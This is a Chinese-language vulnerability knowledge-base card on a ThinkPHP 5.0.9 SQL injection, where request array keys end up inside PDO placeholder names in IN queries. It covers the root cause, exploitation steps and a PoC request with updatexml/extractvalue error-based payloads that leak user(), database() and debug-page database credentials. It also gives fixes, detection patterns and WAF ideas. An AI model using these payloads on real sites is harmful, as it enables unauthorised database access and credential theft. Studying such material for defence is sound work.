---
id: web-generic-sqli-thinkphp509-where-in-array-key-placeholder-injection
title: ThinkPHP 5.0.9 where('id','in',$ids) 的 IN 查询数组键注入：input('ids/a') 的数组键被拼进 PDO 占位符名 :where_id_in_<键>，原生预编译在 prepare 阶段由 updatexml 报错回显 user()/database()（子查询不可用）
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp509-where-in-array-key-placeholder-injection
tags:
- php
- thinkphp
- thinkphp5
- sqli
- in-query
- array-injection
- placeholder
- prepare
- error-based
- updatexml
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1425
  verified_at: '2026-12-20T13:25:59+08:00'
  notes: '已对照原文及 27 张图核对：input(''ids/a'') 数组接收（手册 /a 修饰符）、parseWhereItem IN 分支用数组键拼 where_id_in_<k>、whereStr 为 id IN (:where_id_in_0,updatexml(...))、ATTR_EMULATE_PREPARES=>false 原生 prepare 报错（[10501] PDOException / XPATH syntax error: '' root@localhost''）、debug Exception Data 含 Database Config、子查询不可用、in/like/not like/not in 触发点均与原文/截图一致；PoC 未在本机执行'
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp509-where-in-array-key-placeholder-injection/
draft: false
kb_aliases:
- ThinkPHP 5.0.9 IN 查询注入
- ThinkPHP 5.0.9 SQL 注入
- ids[0,updatexml(0,concat(0xa,user()),0)]=1
- where_id_in_ 占位符名注入
- input ids/a 数组键注入
- parseWhereItem IN 分支键名拼接
- TP5 IN 查询数组键注入
---

## 一句话结论

ThinkPHP 5.0.9 里，控制器用 `input('ids/a')` 把请求参数按数组接收后传给 `where('id','in',$ids)` 时，`Query::parseWhereItem()` 的 IN 分支会遍历这个数组，把**数组的键名** `$k` 直接拼进绑定占位符名 `where_id_in_<k>`，最终生成 `` `id` IN (:where_id_in_0,updatexml(...)) `` 这样的 SQL。因为 ThinkPHP 的 PDO 连接默认 `PDO::ATTR_EMULATE_PREPARES => false`，SQL 文本被送往 MySQL 做原生 prepare，`updatexml` 在解析/编译阶段即执行并报错回显，从而能爆 `user()`、`database()` 等编译期常量函数的值（debug 页面还会带出数据库配置）；子查询依赖表数据，prepare 阶段不会执行，所以“只能报错取基础信息、无法子查询”，危害较窄。

## 原理

- **入口把请求数组直接交给 IN 条件**：demo 控制器 `$ids = input('ids/a'); $t->where('id', 'in', $ids)->select();`。ThinkPHP 5.0 默认变量修饰符是 `/s`（强制字符串），`/a` 表示强制按数组类型接收（同类的还有 `/d` `/b` `/f`）；于是 `ids[<任意字符串>]=<值>` 会被 PHP 解析成以该字符串为键的数组，原样进入查询构造器。
- **where('id','in',$ids) 的落点**：`Query::select()` → `Builder::select()` → `parseWhere()` → `buildWhere()` → `parseWhereItem($field='id', $val=['in', $ids], …)`。`parseWhereItem` 里 `elseif (in_array($exp, ['NOT IN', 'IN']))` 分支先做 `$value = is_array($value) ? $value : explode(',', $value);`——传入的 `$ids` 本来就是数组，保持原样。
- **键名进了占位符名**：当 `array_key_exists($field, $binds)` 成立时（字段 `id` 在 where 的绑定表 `$binds` 中），代码在 `foreach ($value as $k => $v)` 里执行 `$bindKey = $bindName . '_in_' . $k;`、`$bind[$bindKey] = [$v, $bindType];`、`$array[] = ':' . $bindKey;`，最后 `$zone = implode(',', $array)`。这里 `$bindName = 'where_id'`，而 `$k` 是攻击者完全可控的数组**键**，不做任何过滤就被拼进 `$bindKey`。数组的值 `$v` 只被当作绑定值，反而无关紧要。
- **实际拼出的 SQL**：提交 `ids[0,updatexml(0,concat(0xa,user()),0)]=1` 时，PHP 得到的数组是 `['0,updatexml(0,concat(0xa,user()),0)' => '1']`，于是得到 `` `id` IN (:where_id_in_0,updatexml(0,concat(0xa,user()),0)) ``。前一个元素 `:where_id_in_0` 仍被 PDO 识别为命名占位符，逗号后的 `updatexml(...)` 则原样留在 SQL 文本里。
- **为什么在 prepare 阶段就报错**：ThinkPHP 5 的 PDO 连接参数里 `PDO::ATTR_EMULATE_PREPARES => false`（关闭模拟预处理）。PDO 把带占位符的 SQL 直接发给 MySQL 做 `COM_STMT_PREPARE`，`updatexml()` 这类不依赖表数据、可在解析/优化期求值的函数会立即执行并抛出 XPath 语法错误（`SQLSTATE[HY000]: General error: 1105 XPATH syntax error: ' root@localhost'`），错误文本随 debug 异常页回显。
- **为什么子查询不可用**：原生 prepare 阶段只做解析/解析后优化，不接触表数据；`(select password from user limit 1)` 这类子查询要等真正执行才能求值，而 prepare 已因前面的报错中断（或根本不会执行到 execute），所以爆不出表数据，只能拿 `user()`、`database()` 一类“编译期常量函数”的值。这是该漏洞被评为“鸡肋”的原因。
- **debug 页的额外泄露**：`app_debug` 打开时，PDOException 的异常数据页会列出 `Database Config`（hostname、database、username、password 等）和出错 SQL，等于直接交出数据库连接配置——这也是文章强调“生产环境必须关闭 debug”的原因。

## 触发条件

- 目标为 ThinkPHP 5.0.9（文章按该版本下载复现，演示代码即 vulhub 的 in-sqlinjection demo 形态）。
- 控制器把用户可控参数以数组形式传入 `where(..., 'in'|'not in'|'like'|'not like', $array)` 之类的条件（如 `input('ids/a')`、`I('ids/a')`，或直接接收 `$_GET`/`$_POST` 数组），也就是说“IN 条件的值”来自请求数组。
- 数据库为 MySQL；框架的 PDO 连接保持默认 `ATTR_EMULATE_PREPARES => false`（ThinkPHP 5 默认）。
- 报错需要回显：`app_debug` 打开（文章指出 5 系列默认开启 debug，生产环境才要求关闭），否则只能靠盲打或依赖其它入口。

## 利用步骤

1. 找到把请求数组传给 IN 条件的查询点（参数带 `/a` 修饰符，或直接以数组形式进入 where）。用普通 `?ids[]=1` 观察查询行为，确认数组被接收。
2. 构造“键名带 SQL 片段、值为任意”的参数：`?ids[0,updatexml(0,concat(0xa,user()),0)]=1`。键名以 `0` 开头是为了让 `:where_id_in_0` 仍是一个合法占位符，逗号之后才是注入片段。
3. 观察响应：debug 模式下出现 `[10501] PDOException … SQLSTATE[HY000]: General error: 1105 XPATH syntax error: ' root@localhost'`，即回显了 `user()`。
4. 替换函数收集基础信息：`database()`、`version()`、`@@datadir` 等（把 `updatexml` 换成 `extractvalue(1,concat(0xa,<expr>))` 同样可用）；同时翻看异常页的 Exception Data，数据库配置（库名、账号、密码、host）常被直接列出。
5. 想读表数据时此入口不可行（prepare 阶段不执行子查询），应换其它可执行的注入点或另行盲注。

## PoC

```http
GET /public/index.php?ids[0,updatexml(0,concat(0xa,user()),0)]=1 HTTP/1.1
Host: target
```

控制器代码形态（文章 demo）：

```php
public function index()
{
    $ids = input('ids/a');
    $t = new User();
    $result = $t->where('id', 'in', $ids)->select();
    foreach ($result as $row) {
        echo "<p>Hello, {$row['username']}</p>";
    }
}
```

实际拼出的 SQL（debug 断点可见）：

```sql
SELECT * FROM `user` WHERE `id` IN (:where_id_in_0,updatexml(0,concat(0xa,user()),0))
```

回显：

```text
SQLSTATE[HY000]: General error: 1105 XPATH syntax error: ' root@localhost'
```

## 变体与关联

- **同一分支的其它运算符**：文章指出 `in` 之外，`like`、`not like`、`not in` 等 IN 分支附近的数组值处理同样会把数组键名拼进占位符名，可用同一 payload 形态尝试。
- **报错函数的替换**：`updatexml` 外还有 `extractvalue`；被过滤时也可尝试 `floor(rand()*2)` 等其它编译期报错表达式。
- **原生预编译报错边界**：[[web-generic-sqli-pdo-native-prepare-error-injection-boundary]] 讲的是“prepare 阶段只能爆常量函数、子查询不生效”的通用语义；本卡是它在 ThinkPHP 5.0.9 `where(...,'in',$array)` 数组键名上的具体载体。
- **同框架其它数组入口**：[[web-generic-sqli-thinkphp5-parsedata-inc-dec-array-injection]]（insert/update 的 `inc/dec` 数组）、[[web-generic-sqli-thinkphp5-order-array-key-field-injection]]（order 数组键，CVE-2018-16385）、[[web-generic-sqli-thinkphp50-where-array-between-branch-quote-escape]]（where 数组 BETWEEN 分支）；ThinkPHP 3 的对应物见 [[web-generic-sqli-thinkphp32-update-bind-placeholder-strtr-injection]]（bind 占位符）与 [[web-generic-sqli-thinkphp32-find-options-where-string-injection]]（find options 污染）。
- **修复方向**：不要用请求数组做 IN 条件的值（先取 `array_values`/`intval` 白名单），升级到修复版本；框架层面不再用数组键生成绑定参数名。

## 检测与防御

- **生产关闭 debug**：`app_debug => false`，异常页不回显 SQL、异常数据与数据库配置。
- **输入侧**：IN 条件的值若来自请求，强制 `intval` 或字段白名单（`array_map('intval', $ids)`），禁止把用户可控数组原样交给 `where()` 的 IN/`exp` 等位置。
- **升级**：使用已修复该占位符名拼接问题的 ThinkPHP 版本。
- **检测**：请求参数名中出现 `[` 且键内含 `(`、`,`、`updatexml`、`extractvalue`、`concat(`、`user()`；Web/DB 日志出现 `PDOException`、`XPATH syntax error`、`SQLSTATE[HY000]`，尤其是 `where_id_in_` 占位符附近出现非常规字符。
- **兜底**：数据库账号最小权限；WAF 规则拦截含 SQL 函数名的数组键名。
